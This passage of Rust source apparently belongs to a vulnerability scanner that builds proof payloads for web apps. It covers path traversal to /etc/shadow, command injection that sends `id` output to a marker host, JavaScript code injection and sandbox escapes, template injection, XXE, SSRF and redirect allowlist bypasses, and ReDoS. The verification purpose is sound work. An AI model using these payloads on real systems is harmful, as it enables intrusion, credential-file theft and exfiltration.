        (&["Authorization"], "{token}"),
        (&["x-access-token", "x-auth-token"], "{token}"),
    ];
    let mut out = Vec::new();
    for (names, value) in places {
        for token in &tokens {
            let value = value.replace("{token}", &token.token);
            let headers = names.iter().map(|name| ((*name).to_owned(), value.clone()));
            out.push(Attempt {
                verb,
                target: target.clone(),
                body: None,
                headers: headers.collect(),
                signal: Signal::ForgedTokenAccepted(Box::new(token.clone())),
            });
        }
    }
    out
}

/// The uploaded file that holds the payload of this probe.
fn uploaded(probe: &Probe) -> Option<&super::plan::Document> {
    probe.multipart.as_ref()?.document.as_ref()
}

/// Uploads of a page the browser renders, named with the per-run token: an `.html` document, then
/// an `.svg` image (an extension list that forgets SVG lets it through), under the route's own file
/// field first and then the names upload forms commonly use.
fn upload_attempts(probe: &Probe, canary: &Canary, verb: &'static str) -> Vec<Attempt> {
    let marker = format!("JSSUPLOAD {}", canary.token);
    let mut fields: Vec<String> = probe
        .multipart
        .as_ref()
        .map(|form| form.file_fields.clone())
        .unwrap_or_default();
    if let Entry::Body(Some(field)) = &probe.entry {
        fields.push(field.clone());
    }
    fields.extend(super::plan::UPLOAD_FIELDS.map(str::to_owned));
    let mut seen = std::collections::BTreeSet::new();
    fields.retain(|field| seen.insert(field.clone()));
    let target = fill_remaining(&probe.path, &probe.path_fillers);
    let boundary = format!("jsspector{}", canary.token);
    let documents = [
        (
            "html",
            "text/html",
            format!("<!doctype html><html><body><p>{marker}</p></body></html>"),
        ),
        (
            "svg",
            "image/svg+xml",
            format!(
                "<svg xmlns=\"http://www.w3.org/2000/svg\"><text y=\"20\">{marker}</text></svg>"
            ),
        ),
    ];
    let mut out = Vec::new();
    for (extension, content_type, document) in &documents {
        let name = format!("jss-{}.{extension}", canary.token);
        for field in &fields {
            let mut body = String::new();
            for (sibling, value) in probe.siblings.iter().chain(&probe.body_requires) {
                let value = member_words(value);
                body.push_str(&format!(
                    "--{boundary}\r\nContent-Disposition: form-data; name=\"{sibling}\"\r\n\r\n{value}\r\n"
                ));
            }
            body.push_str(&format!(
                "--{boundary}\r\nContent-Disposition: form-data; name=\"{field}\"; filename=\"{name}\"\r\nContent-Type: {content_type}\r\n\r\n{document}\r\n--{boundary}--\r\n"
            ));
            out.push(Attempt {
                verb,
                target: target.clone(),
                body: Some(body),
                headers: vec![(
                    "Content-Type".to_owned(),
                    format!("multipart/form-data; boundary={boundary}"),
                )],
                signal: Signal::ServedUpload {
                    name: name.clone(),
                    marker: marker.clone(),
                },
            });
        }
    }
    out
}

/// How long a pattern must keep the application from answering before it counts as blocking it.
pub(super) const REDOS_SLOW_MS: u64 = 2_000;

/// Patterns whose backtracking grows as a polynomial of the subject's length, ending in the
/// per-run token so they never match: `(?:.*){k}token` then the same written out (`.*.*…token`,
/// for a check that rejects braces or groups). Raising `k` one step multiplies the time by a few
/// times, so the first slow step blocks the app for seconds, not hours, whatever text the route
/// matches it against; a route that matches only a few characters never gets slow.
fn redos_payloads(canary: &Canary) -> Vec<(String, Signal)> {
    let literal = canary.token.clone();
    let signal = Signal::SlowResponse {
        min_ms: REDOS_SLOW_MS,
        literal: literal.clone(),
    };
    (3..=24)
        .map(|k| format!("(?:.*){{{k}}}{literal}"))
        .chain((3..=24).map(|k| format!("{}{literal}", ".*".repeat(k))))
        .map(|value| (value, signal.clone()))
        .collect()
}

/// The ways a template engine evaluates a JavaScript expression and writes its value: EJS,
/// Lodash, Underscore and Eta (`<%= %>`), Lodash's ES delimiter (`${}`), Pug (`#{}` in a tag's
/// text), Nunjucks (`{{ }}`, which reaches JavaScript through a function's constructor) and doT
/// (`{{= }}`). Handlebars evaluates no expression and has no entry here.
fn template_wrappers(expression: &str) -> [String; 5] {
    let quoted = expression.replace('"', "\\\"");
    [
        format!("<%= {expression} %>"),
        format!("${{{expression}}}"),
        format!("p #{{{expression}}}"),
        format!("{{{{range.constructor(\"return {quoted}\")()}}}}"),
        format!("{{{{={expression}}}}}"),
    ]
}

/// `fs`, for code that runs in the program but has no `require`. `process.getBuiltinModule` exists from
/// Node 22.3 and 20.16, in CommonJS and ES modules alike; `process.mainModule.require` covers older
/// CommonJS apps.
const HOST_FS: &str =
    "(process.getBuiltinModule?process.getBuiltinModule('fs'):process.mainModule.require('fs'))";

/// The system files that code reads as a proof, and how each is seen in an answer.
fn system_files() -> [(&'static str, Signal); 2] {
    ["/etc/shadow", "/etc/passwd"].map(|path| {
        let signal = Signal::Base64FileRead {
            path: path.to_owned(),
            encoded_prefix: "cm9vdDo".to_owned(), // base64("root:")
            decoded_prefix: "root:".to_owned(),
        };
        (path, signal)
    })
}

/// EJS makes `escapeFn = escapeFn || <the option>;` the first line of a page's code when it is told to
/// make it for a client. What the code returns there is the page.
fn ejs_option_payloads() -> Vec<(String, Signal)> {
    let files = system_files().into_iter();
    let read = |path| format!("1;return {HOST_FS}.readFileSync('{path}').toString('base64')");
    files.map(|(path, signal)| (read(path), signal)).collect()
}

/// Code for the package `notevil` that gets out of it: it gives no `Function` of the program to the
/// code it runs, but `text.match(pattern)` calls the `exec` of the pattern itself, and a property can
/// be copied without being read. A sum proves nothing here, it is what the package is for.
fn notevil_payloads(canary: &Canary, nonce: u32) -> Vec<(String, Signal)> {
    let outside = |code: &str| {
        format!(
            "(function(){{var r=/x/;Object.defineProperty(r,'exec',Object.getOwnPropertyDescriptor((function(){{}}).__proto__,'constructor'));return {}.match(r)()}})()",
            json_string(code)
        )
    };
    let files = system_files().into_iter();
    let mut out: Vec<(String, Signal)> = files
        .map(|(path, signal)| {
            let read = format!("return {HOST_FS}.readFileSync('{path}').toString('base64')");
            (outside(&read), signal)
        })
        .collect();
    let hit = canary.written_file(nonce);
    let write = format!("{HOST_FS}.writeFileSync('{hit}','1')");
    out.push((outside(&write), Signal::FileWritten(hit)));
    out
}

/// Template code that reads a system file through the template engine, base64-encoded, then a
/// per-run product the engine computes: the first proves code execution, the second that the
/// text was evaluated where code execution is closed.
fn template_injection_payloads(canary: &Canary, nonce: u32) -> Vec<(String, Signal)> {
    let mut out = Vec::new();
    for (path, signal) in system_files() {
        let expression = format!("{HOST_FS}.readFileSync('{path}').toString('base64')");
        for wrapped in template_wrappers(&expression) {
            out.push((wrapped, signal.clone()));
        }
    }
    let (left, right, expected) = arithmetic_proof(canary, nonce, b't');
    let signal = Signal::ComputedResponse {
        expected,
        kind: ComputedResponseKind::TemplateExpression,
    };
    for wrapped in template_wrappers(&format!("{left}*{right}")) {
        out.push((wrapped, signal.clone()));
    }
    out
}

/// The payload strings for a probe, each with the signal it would trip. A read-marker payload is
/// confirmed in the response; a write- or call-marker payload, out of band. The command-injection
/// arm reads the probe's shell-quote and `path.dirname` context so the separator survives the exact
/// way the handler builds and transforms the command.
fn payloads(probe: &Probe, canary: &Canary, nonce: u32) -> Vec<(String, Signal)> {
    let class = probe.class;
    match class {
        // Joined to the folder of the views, and nothing without an ending is read: the climb goes
        // to the root from any depth.
        VulnClass::PathTraversal if probe.through == Through::PageLayout => {
            let file = canary.planted_file();
            let endings = PLANTED_SUFFIXES.iter().filter(|ending| !ending.is_empty());
            let up = "../".repeat(12);
            let name = file.trim_start_matches('/');
            endings
                .map(|ending| (format!("{up}{name}{ending}"), Signal::InResponse))
                .collect()
        }
        VulnClass::PathTraversal => {
            let file = canary.planted_file();
            let name = file.trim_start_matches('/');
            // First prove an unmistakable OS-file read in the disposable Linux container. Keep
            // the canary variants as a fallback for applications that impose a filename constraint.
            // `/etc/shadow` is the highest-impact target when readable; `/etc/passwd` is the
            // portable non-root fallback.
            let shadow = "etc/shadow";
            let shadow_signal = Signal::ResponseContains("root:".to_owned());
            let passwd = "etc/passwd";
            let passwd_signal = Signal::ResponseContains("root:x:0:0:root:".to_owned());
            let mut out = vec![
                (format!("/{shadow}"), shadow_signal.clone()),
                (format!("/{passwd}"), passwd_signal.clone()),
                (file.clone(), Signal::InResponse),
                (format!("/{name}"), Signal::InResponse),
            ];
            // Try absolute, extension-bearing canaries before the traversal matrix. Media and
            // document handlers commonly combine `path.isAbsolute(input)` with an extension
            // allow-list before reading the file. These values satisfy both gates without being
            // tied to a target application, and still prove the exact read through the token.
            for ext in PLANTED_MEDIA_SUFFIXES {
                out.push((format!("/{name}{ext}"), Signal::InResponse));
            }
            for depth in [1usize, 3, 6, 10, 16, 24] {
                let up = "../".repeat(depth);
                out.push((format!("{up}{shadow}"), shadow_signal.clone()));
                out.push((
                    format!("{}etc%2fshadow", "..%2f".repeat(depth)),
                    shadow_signal.clone(),
                ));
                out.push((format!("{up}{passwd}"), passwd_signal.clone()));
                out.push((
                    format!("{}etc%2fpasswd", "..%2f".repeat(depth)),
                    passwd_signal.clone(),
                ));
                out.push((format!("{up}{name}"), Signal::InResponse));
                out.push((
                    format!("{}{name}", "..%2f".repeat(depth)),
                    Signal::InResponse,
                ));
            }
            // Some read handlers require the attacker-controlled path to carry a specific file
            // extension before opening it (`if (!p.endsWith('.json')) reject`, or an allow-list of
            // extensions). The canary is planted under each common extension (see
            // [`PLANTED_SUFFIXES`]) with valid-JSON token content, so a climb whose value *ends* in
            // one of those extensions satisfies such a guard and still reads a real out-of-base
            // token file. Additive: a handler with no extension guard is already covered by the
            // bare-name payloads above.
            for ext in PLANTED_SUFFIXES.iter().filter(|ext| !ext.is_empty()) {
                for depth in [1usize, 3, 6, 10, 16, 24] {
                    let up = "../".repeat(depth);
                    out.push((format!("{up}{name}{ext}"), Signal::InResponse));
                }
            }
            out
        }
        VulnClass::CommandInjection => command_injection_payloads(probe, canary, nonce),
        VulnClass::TemplateInjection if probe.through == Through::EjsOption => {
            ejs_option_payloads()
        }
        VulnClass::TemplateInjection => template_injection_payloads(canary, nonce),
        VulnClass::Redos => redos_payloads(canary),
        // A per-run foreign origin; then the forms a weak allowlist lets through: `null` (a
        // sandboxed frame or a `data:` page sends it), a name that only starts like a trusted one,
        // and the HTTPS spelling.
        VulnClass::CrossOriginAccess => {
            let host = canary.foreign_host();
            [
                format!("http://{host}"),
                "null".to_owned(),
                format!("http://localhost.{host}"),
                format!("https://{host}"),
            ]
            .into_iter()
            .map(|origin| (origin.clone(), Signal::CrossOriginCredentialed(origin)))
            .collect()
        }
        // Names every object inherits from `Object.prototype`; the per-run names it lacks are the
        // controls.
        VulnClass::UnsafeReflection => {
            let signal = Signal::InheritedMember {
                absent: [format!("{}a", canary.token), format!("{}b", canary.token)],
            };
            [
                "constructor",
                "toString",
                "valueOf",
                "hasOwnProperty",
                "__lookupGetter__",
            ]
            .into_iter()
            .map(|name| (name.to_owned(), signal.clone()))
            .collect()
        }
        // A per-run host outside the app, written the ways a redirect leaves it: scheme-relative,
        // a backslash a browser reads as a slash, and absolute. A check that only requires a
        // leading `/` lets the first two through.
        VulnClass::OpenRedirect => {
            let host = canary.foreign_host();
            let signal = Signal::RedirectsTo(host.clone());
            let past = probe.loose_check.iter();
            let past = past.flat_map(|check| redirects_past(check, &host));
            // See [`redirect_spellings`].
            past.map(|(value, host)| (value, Signal::RedirectsTo(host)))
                .chain(redirect_spellings(&host).map(|value| (value, signal.clone())))
                .collect()
        }
        VulnClass::CodeInjection if probe.through == Through::Notevil => {
            notevil_payloads(canary, nonce)
        }
        VulnClass::CodeInjection => {
            // Prefer a recognizable read-only proof of arbitrary server-side JavaScript execution.
            // The target process base64-encodes the file so the report command can extract and
            // decode the exact file bytes without retaining the surrounding authenticated page.
            // `/etc/shadow` succeeds only when the disposable app container runs with permission;
            // `/etc/passwd` is the universal fallback. Neither path is tied to an application.
            let file_signal = |path: &str| Signal::Base64FileRead {
                path: path.to_owned(),
                encoded_prefix: "cm9vdDo".to_owned(), // base64("root:")
                decoded_prefix: "root:".to_owned(),
            };
            let shadow_js = "require('fs').readFileSync('/etc/shadow').toString('base64')";
            let passwd_js = "require('fs').readFileSync('/etc/passwd').toString('base64')";
            let shadow_signal = file_signal("/etc/shadow");
            let passwd_signal = file_signal("/etc/passwd");

            // The arithmetic response oracle remains a portable fallback for ESM applications and
            // constrained eval contexts where CommonJS `require` is unavailable.
            let (left, right, expected) = arithmetic_proof(canary, nonce, b'j');
            let arithmetic_js = format!("{left}*{right}");
            let arithmetic_signal = Signal::ComputedResponse {
                expected,
                kind: ComputedResponseKind::JavaScriptArithmetic,
            };
            // The out-of-band fallbacks make a blind hit visible regardless of the module system the
            // app runs under. The file-write proof uses
            // `require('fs')`, which exists only in a CommonJS module. The callback proof uses the
            // global `fetch` (Node 18+, present in both CommonJS and ES modules — an ESM app has no
            // `require`), making a benign out-of-band request to the marker service carrying this
            // probe's token; a reachable hit in the marker log is the signal, exactly as the
            // blind-command-injection callback is. Nothing here is tied to a specific target.
            let hit = canary.written_file(nonce);
            let write_js = format!("require('fs').writeFileSync('{hit}','1')");
            let write_signal = Signal::FileWritten(hit.clone());
            // A Node `vm` context is not a security boundary when an application injects a host
            // function into it. Calling `constructor.constructor` through that host function
            // reaches the outer Function constructor even when `require` is absent inside the
            // context. `brep` is a common name for the host API exposed by CAD evaluators. Keep the
            // optional capability lookup inside a function-level try/catch: an uncaught ReferenceError
            // would otherwise terminate a Node process whose direct `eval` receives this probe before
            // the portable callback/file probes get a chance to run.
            let host_function_escape_js = format!(
                "(function(){{try{{return brep.box.constructor.constructor('return process')().getBuiltinModule('fs').writeFileSync('{hit}','1')}}catch(e){{return null}}}})()"
            );
            let token = canary.service_token(nonce);
            let callback_js = format!(
                "fetch('{}://{}/{token}')",
                canary.marker_scheme(),
                canary.marker_host()
            );
            let callback_signal = Signal::ServiceReached(token);
            // Each payload is produced both bare (the whole evaluated string) and as a string/stmt
            // breakout, so it lands whether the tainted value is the entire `eval` argument or is
            // interpolated inside a larger evaluated expression.
            let shape = |js: &str| {
                [
                    js.to_owned(),
                    format!("');{js};//"),
                    format!("\");{js};//"),
                    format!(";{js};"),
                ]
            };
            let arithmetic = shape(&arithmetic_js);
            let shadow = shape(shadow_js);
            let passwd = shape(passwd_js);
            let callback = shape(&callback_js);
            let write = shape(&write_js);
            let host_function_escape = shape(&host_function_escape_js);
            let mut out: Vec<(String, Signal)> = vec![
                (shadow[0].clone(), shadow_signal.clone()),
                (passwd[0].clone(), passwd_signal.clone()),
                (host_function_escape[0].clone(), write_signal.clone()),
                (arithmetic[0].clone(), arithmetic_signal.clone()),
                (callback[0].clone(), callback_signal.clone()),
                (write[0].clone(), write_signal.clone()),
            ];
            // A whole-input eval needs no quote breakout. Try every bare, syntactically valid proof
            // before a shape that can be invalid in the wrong surrounding quote; an uncaught eval
            // SyntaxError must not kill a direct sink before its callback/file oracle runs.
            let shaped = shadow
                .iter()
                .zip(&passwd)
                .zip(&host_function_escape)
                .zip(&callback)
                .zip(&write)
                .zip(&arithmetic);
            for (((((shadow, passwd), host_escape), callback), write), arithmetic) in shaped.skip(1)
            {
                out.push((shadow.clone(), shadow_signal.clone()));
                out.push((passwd.clone(), passwd_signal.clone()));
                out.push((host_escape.clone(), write_signal.clone()));
                out.push((callback.clone(), callback_signal.clone()));
                out.push((write.clone(), write_signal.clone()));
                out.push((arithmetic.clone(), arithmetic_signal.clone()));
            }
            out
        }
        VulnClass::Xxe => {
            // A document whose external entity names a file (or the marker URL) and whose root's
            // text is that entity: a parser that resolves it puts the file into the document.
            // `/etc/passwd` is an unmistakable OS-file read in the disposable Linux container; the
            // planted canary proves the same read where the response only echoes short text; the
            // marker URL covers a handler that never returns the document (blind XXE).
            let passwd = Signal::ResponseContains("root:x:0:0:root:".to_owned());
            let token = canary.service_token(nonce);
            vec![
                (xxe_document("file:///etc/passwd"), passwd),
                (
                    xxe_document(&format!("file://{}", canary.planted_file())),
                    Signal::InResponse,
                ),
                (
                    xxe_document(&canary.service_url(nonce)),
                    Signal::ServiceReached(token),
                ),
            ]
        }
        VulnClass::Ssrf => {
            // Point the request at the marker service; a reachable hit is the signal.
            let token = canary.service_token(nonce);
            let mut out = vec![(
                canary.service_url(nonce),
                Signal::ServiceReached(token.clone()),
            )];
            if let Some(url) = canary.local_dns_service_url_for_token(&token) {
                out.push((url, Signal::ServiceReached(token.clone())));
            }
            if let Some(url) = canary.public_service_url_for_token(&token) {
                out.push((url, Signal::ServiceReached(token.clone())));
            }
            // Markup for the page of a browser asks for the address; the page itself goes to none.
            if let Some(page @ PageInput::Markup { .. }) = probe.page {
                let ways = |(url, signal): (String, Signal)| {
                    let ways = page.attacks(&url).into_iter();
                    ways.map(move |way| (way, signal.clone()))
                };
                return out.into_iter().flat_map(ways).collect();
            }
            // A handler that gates the URL on a substring/prefix allowlist (`url.includes("site.com")`)
            // rejects each bare marker URL above before the sink. For every mined allow token, re-shape
            // each marker URL so it carries the token where it cannot change the effective host (as URL
            // userinfo, or in the path/query/fragment) and still lands at the marker. The bare URLs stay
            // in the list so a mis-mined gate that does not actually block is still reproduced.
            if !probe.allow_tokens.is_empty() {
                let mut bypass = Vec::new();
                for (base, signal) in &out {
                    for allow in &probe.allow_tokens {
                        for variant in allowlist_bypass_variants(base, allow) {
                            bypass.push((variant, signal.clone()));
                        }
                    }
                }
                out.extend(bypass);
            }
            // A check that is known to refuse the plain address: what passes it goes first.
            if let Some(check) = &probe.loose_check {
                let past = requests_past(check, &canary.service_url(nonce));
                let past = past.into_iter();
                let signal = Signal::ServiceReached(token);
                out.splice(0..0, past.map(|url| (url, signal.clone())));
            }
            out
        }
        _ => Vec::new(),
    }
}

/// The host that a listed text names, with its scheme and without the port: `https` and
/// `good.example` of `https://good.example:8443`.
fn listed_host(entry: &str) -> Option<(&str, &str)> {
    let (scheme, rest) = entry.split_once("://").unwrap_or(("https", entry));
    let host = rest.split(['/', '?', '#']).next()?;
    (!host.is_empty()).then_some((scheme, host))
}

/// The addresses of the foreign `host` that pass a loose check, each with the host that a browser
/// goes to: a listed text stands in the query, behind the `#`, as the user, or as a part of the
/// host that whoever has a domain names as they like.
fn redirects_past(check: &LooseCheck, host: &str) -> Vec<(String, String)> {
    let mut out: Vec<(String, String)> = Vec::new();
    for entry in &check.entries {
        match (check.place, check.asks) {
            (Place::Address, Asks::Contains | Asks::Ends) => {
                for address in [
                    format!("https://{host}/?x={entry}"),
                    format!("https://{host}/#{entry}"),
                ] {
                    out.push((address, host.to_owned()));
                }
            }
            (Place::Address, Asks::Begins) if entry == "/" => {
                out.push((format!("//{host}/"), host.to_owned()));
            }
            (Place::Address, Asks::Begins) => match entry.split_once("://") {
                Some((scheme, listed)) if !listed.is_empty() => {
                    // Behind a port no more letters can follow, and behind a user no other one.
                    if !listed.contains([':', '@']) {
                        let below = format!("{listed}.{host}").to_ascii_lowercase();
                        out.push((format!("{scheme}://{below}/"), below));
                    }
                    out.push((format!("{scheme}://{listed}@{host}/"), host.to_owned()));
                }
                _ => {}
            },
            (Place::Host, Asks::Contains | Asks::Begins) => {
                if let Some((scheme, listed)) = listed_host(entry) {
                    let below = format!("{}.{host}", listed.trim_matches('.')).to_ascii_lowercase();
                    out.push((format!("{scheme}://{below}/"), below));
                }
            }
            // `other-good.example` ends with `good.example`, and is another domain.
            (Place::Host, Asks::Ends) => {
                let own = host.split('.').next().unwrap_or(host);
                let beside = format!("{own}{entry}").to_ascii_lowercase();
                if !entry.starts_with('.') {
                    out.push((format!("https://{beside}/"), beside));
                }
            }
            (_, Asks::AnyDot) => {
                if let Some((scheme, other)) = listed_host(entry) {
                    let other = other.to_ascii_lowercase();
                    out.push((format!("{scheme}://{other}/"), other));
                }
            }
        }
    }
    out
}

/// The addresses of the marker that pass a loose check. A check of the host asks for a name that
/// only a domain server could lead to the marker, and there is none.
fn requests_past(check: &LooseCheck, marker: &str) -> Vec<String> {
    let mut out = Vec::new();
    let Some((_, at_marker)) = marker.split_once("://") else {
        return out;
    };
    if check.place == Place::Host {
        return out;
    }
    for entry in &check.entries {
        match check.asks {
            Asks::Contains | Asks::Ends => {
                out.push(format!("{marker}?x={entry}"));
                out.push(format!("{marker}#{entry}"));
            }
            Asks::Begins => {
                if let Some((scheme, listed)) = entry.split_once("://")
                    && !listed.is_empty()
                {
                    out.push(format!("{scheme}://{listed}@{at_marker}"));
                }
            }
            Asks::AnyDot => {}
        }
    }
    out
}

/// Variants of a marker URL that embed an allowlisted host substring the handler's URL gate requires
/// (`url.includes("site.com")`, `url.startsWith("https://site.com")`) while keeping the marker as the
/// effective host. Three placements cover the common substring/prefix allowlist shapes: the token as URL
/// *userinfo* (`scheme://site.com@marker/...`, which still *begins* `scheme://site.com` and contains it),
/// appended as a *query* parameter, and as a URL *fragment* (so a string that must *end* with the token
/// does). Each keeps the probe token in the marker URL's path, so a hit is still attributed to this probe
/// and tells this reproduction from the app's ordinary traffic.
fn allowlist_bypass_variants(base: &str, token: &str) -> Vec<String> {
    let mut out = Vec::new();
    if let Some(pos) = base.find("://") {
        let (scheme, rest) = base.split_at(pos + 3);
        out.push(format!("{scheme}{}@{rest}", encode(token)));
    }
    let sep = if base.contains('?') { '&' } else { '?' };
    out.push(format!("{base}{sep}jss_allow={}", encode(token)));
    out.push(format!("{base}#{token}"));
    out
}

/// The list for a path with one attempt for each ending of the planted file in front. An app that
/// asks for one ending refuses every other name alike, and after many equal refusals the rest of
/// the list is not sent. A route parameter takes one segment, so a value whose slashes are encoded
/// goes first.
pub(super) fn each_ending_first(attempts: Vec<Attempt>) -> Vec<Attempt> {
    let mut met = std::collections::BTreeSet::new();
    let encoded = |attempt: &Attempt| !attempt.target.contains("../");
    let (mut first, rest): (Vec<Attempt>, Vec<Attempt>) =
        attempts.into_iter().partition(|attempt| {
            let text = format!(
                "{} {}",
                attempt.target,
                attempt.body.as_deref().unwrap_or_default()
            );
            let ending = text.split("jss-canary-read").nth(1).map(|rest| {
                let end = rest.find(|c: char| c != '.' && !c.is_ascii_alphanumeric());
                rest.get(..end.unwrap_or(rest.len()))
                    .unwrap_or_default()
                    .to_owned()
            });
            met.insert((ending, encoded(attempt)))
        });
    first.sort_by_key(|attempt| !encoded(attempt));
    first.into_iter().chain(rest).collect()
}

/// The attacks for a value that arrives in a path with its slashes, behind `folders` folders: a
/// file of the system and the planted one, from the root and by a climb that is a little longer
/// than the way up.
pub(super) fn paths_in_place(probe: &Probe, folders: usize, canary: &Canary) -> Vec<Attempt> {
    let up = "../".repeat(folders + 3);
    let planted = canary.planted_file();
    [
        ("/etc/shadow", Signal::ResponseContains("root:".to_owned())),
        (
            "/etc/passwd",
            Signal::ResponseContains("root:x:0:0:root:".to_owned()),
        ),
        (planted.as_str(), Signal::InResponse),
    ]
    .into_iter()
    .flat_map(|(file, signal)| {
        [
            (
                format!("{up}{}", file.trim_start_matches('/')),
                signal.clone(),
            ),
            (file.to_owned(), signal),
        ]
    })
    .filter_map(|(value, signal)| {
        let attempt = place_traversal(probe, &value)?;
        Some(Attempt { signal, ..attempt })
    })
    .collect()
}

/// The commands that prove an injection, each with what its run shows.
fn command_proofs(canary: &Canary, nonce: u32) -> [(String, Signal); 5] {
    let token = canary.service_token(nonce);
    // Every space is written as `${IFS}` so the whole payload is free of spaces and control
    // characters. A shell still word-splits on `$IFS`, but the space-free string can also ride a raw
    // request target (`req.url.split('?')[1]`, a handler that reads the whole query string without
    // decoding it) that an HTTP client would otherwise reject for containing an unescaped space, and
    // it survives percent-encoding into a named query parameter or JSON body unchanged.
    let authority = match canary.marker_host().rsplit_once(':') {
        Some((hostname, port)) if port.parse::<u16>().is_ok() => {
            format!("hostname:\"{hostname}\",port:{port}")
        }
        _ => format!("hostname:\"{}\"", canary.marker_host()),
    };
    let capture_id = format!(
        "id|node${{IFS}}-e${{IFS}}'d=\"\";process.stdin.on(\"data\",c=>d+=c).on(\"end\",()=>require(\"{}\").get({{{authority},path:\"/{token}/id/\"+encodeURIComponent(d.trim())}},r=>r.resume()))'",
        canary.marker_scheme(),
    );
    let (left, right, expected) = arithmetic_proof(canary, nonce, b's');
    let arithmetic_signal = Signal::ComputedResponse {
        expected,
        kind: ComputedResponseKind::ShellArithmetic,
    };
    // `printf` is a POSIX shell builtin. The product is absent from the payload, so reflection alone
    // cannot satisfy either leg; the stderr leg reaches handlers that return a failed command's error.
    let arithmetic = format!("printf${{IFS}}$(({left}*{right}))");
    [
        (
            "id>&2;false".to_owned(),
            Signal::ResponseContains("uid=".to_owned()),
        ),
        ("id".to_owned(), Signal::ResponseContains("uid=".to_owned())),
        (capture_id, Signal::CommandOutputReached(token)),
        (format!("{arithmetic}>&2;false"), arithmetic_signal.clone()),
        (arithmetic, arithmetic_signal),
    ]
}

/// The attacks for a value that a shell reads behind the quote `probe.cmd_quote` and that arrives
/// without the signs `lost`: the first way to start a second command that is left, with an answer
/// that shows its output, one that shows its errors, and a call from outside for one that shows
/// nothing.
pub(super) fn commands_in_place(
    probe: &Probe,
    lost: &str,
    canary: &Canary,
    nonce: u32,
) -> Vec<Attempt> {
    let quote = probe.cmd_quote.map(String::from).unwrap_or_default();
    let mut ways = [(";", ";#"), ("&", " #"), ("|", " #"), ("\n", "\n#")]
        .map(|(start, end)| (format!("{quote}x{start}"), end))
        .to_vec();
    if probe.cmd_quote == Some('"') {
        ways.extend([("$(".to_owned(), ")"), ("`".to_owned(), "`")]);
    }
    let verb = probe.method.verb(&probe.entry);
    let proofs = command_proofs(canary, nonce);
    ways.iter()
        .flat_map(|(start, end)| {
            proofs
                .iter()
                .map(move |(command, signal)| (format!("{start}{command}{end}"), signal))
        })
        .filter(|(value, _)| !value.contains(|sign| lost.contains(sign)))
        .take(3)
        .map(|(value, signal)| place(probe, verb, &value, signal.clone()))
        .collect()
}

/// Command-injection payloads shaped to the exact way the handler builds and transforms the shell
/// command (see [`Probe::cmd_quote`], [`Probe::cmd_dir_segment`]).
///
/// Each payload supplies a shell separator so an injected command runs, then a trailing `#` comment
/// so whatever the vulnerable template appends after the value (a closing quote) is ignored. When the
/// value is interpolated inside a quote, the payload first closes that quote. When the value passes
/// through `path.dirname()` before the sink, a sacrificial trailing `/x` is appended: `dirname` drops
/// it (and nothing else), so the injection lands in the surviving parent portion rather than being
/// discarded as the final segment.
///
/// Two `id` oracles are produced per separator. A reflected oracle is confirmed by `uid=` in the
/// response. A blind oracle pipes the real stdout of `id` into a tiny Node client which URL-encodes
/// it into an out-of-band request to the isolated marker. The verifier decodes and validates that
/// callback as Linux identity output, then includes it in the report. This proves an OS command ran
/// even when `exec(cmd)` discards the child process's output. Arithmetic remains only a portability
/// fallback after both human-readable `id` proofs. The Node client addresses the marker through an
/// options object (no `//` in the command) so an intervening `path.join`/`normalize` cannot collapse
/// the URL. Nothing here is tied to a specific target.
fn command_injection_payloads(probe: &Probe, canary: &Canary, nonce: u32) -> Vec<(String, Signal)> {
    let inners = command_proofs(canary, nonce);
    // `spawn(userInput)` and `execFile(userInput)` do not invoke a shell, so separators are inert.
    // Try the read-only `id` executable directly before the shell-shaped matrix. A response carrying
    // `uid=` (and not carrying it for the benign control) proves attacker control of the executable.
    let direct = vec![
        ("id".to_owned(), Signal::ResponseContains("uid=".to_owned())),
        (
            "/usr/bin/id".to_owned(),
            Signal::ResponseContains("uid=".to_owned()),
        ),
    ];
    let mut out = Vec::new();
    // Separators remain inert when the value is inside shell double quotes, and JSON escaping keeps
    // a literal quote from breaking out. POSIX shells still evaluate command substitution there.
    // Add the same harmless proofs in `$()` form for `JSON.stringify(userValue)` and ordinary
    // double-quoted interpolation; the marker callback remains the blind-execution oracle.
    if probe.cmd_quote == Some('"') {
        out.extend(
            inners
                .iter()
                .map(|(inner, signal)| (format!("$({inner})"), signal.clone())),
        );
    }
    // A known quoted shell context cannot execute a value as an argv[0] directly: the surrounding
    // command treats `id` as data. Lead with the only shell primitive that remains active inside
    // double quotes, then retain the direct-executable probes as a fallback for an imprecise quote
    // inference. This avoids multiplying two known-inert payloads across every mined route before
    // trying the high-confidence proof.
    out.extend(direct);
    for sep in [";", "|", "\n"] {
        for (inner, signal) in &inners {
            let mut value = String::new();
            if let Some(quote) = probe.cmd_quote {
                value.push(quote);
            }
            value.push_str(&format!("x{sep}{inner}{sep}#"));
            if probe.cmd_dir_segment {
                value.push_str("/x");
            }
            out.push((value, signal.clone()));
        }
    }
    out
}

/// Whether a payload can ride a raw request target: it holds only visible ASCII (no spaces, no control
/// characters), which an HTTP client will send verbatim and a handler that reads the whole query string
/// without decoding (`req.url.split('?')[1]`) will see unchanged.
fn client_safe_target(value: &str) -> bool {
    value.bytes().all(|b| (0x21..=0x7e).contains(&b))
}

/// The paths a URL-sourced sink dispatches on: each mined gate path, plus the probe's own route when
/// that is a fixed path. The raw-query command-injection placement tries each, since the handler reaches
/// the sink only for a URL it recognizes (`if (req.url.indexOf('/api/ids') !== -1)`).
fn url_raw_gates(probe: &Probe) -> Vec<String> {
    let mut gates: Vec<String> = probe.gate_paths.clone();
    if !probe.path.is_empty() && !probe.path.contains('{') && !gates.contains(&probe.path) {
        gates.push(probe.path.clone());
    }
    gates
}

/// Puts `value` where the probe said it enters, returning the full request.
/// Insert a mounted middleware's path prefix ahead of a marker URL's path, keeping its scheme,
/// authority (any userinfo included) and token. A middleware registered with `app.use('/mcp', ...)`
/// runs only for requests whose path begins with `/mcp`, and a forward proxy inside it resolves the
/// full original URL (prefix included) against a base; an absolute-form or protocol-relative
/// request-target overrides the host but the router still dispatches on its path, so the request
/// reaches the handler only while that path keeps the mount prefix. For a non-mount entry, or a
/// value that is not an absolute URL, the value is returned unchanged.
fn mount_marker_url(value: &str, probe: &Probe) -> String {
    if probe.method != Method::Use {
        return value.to_owned();
    }
    let prefix = probe.path.trim_end_matches('/');
    if prefix.is_empty() {
        return value.to_owned();
    }
    match value.split_once("://") {
        Some((scheme, rest)) => {
            let (authority, path) = match rest.split_once('/') {
                Some((authority, path)) => (authority, format!("/{path}")),
                None => (rest, String::new()),
            };
            format!("{scheme}://{authority}{prefix}{path}")
        }
        None => value.to_owned(),
    }
}

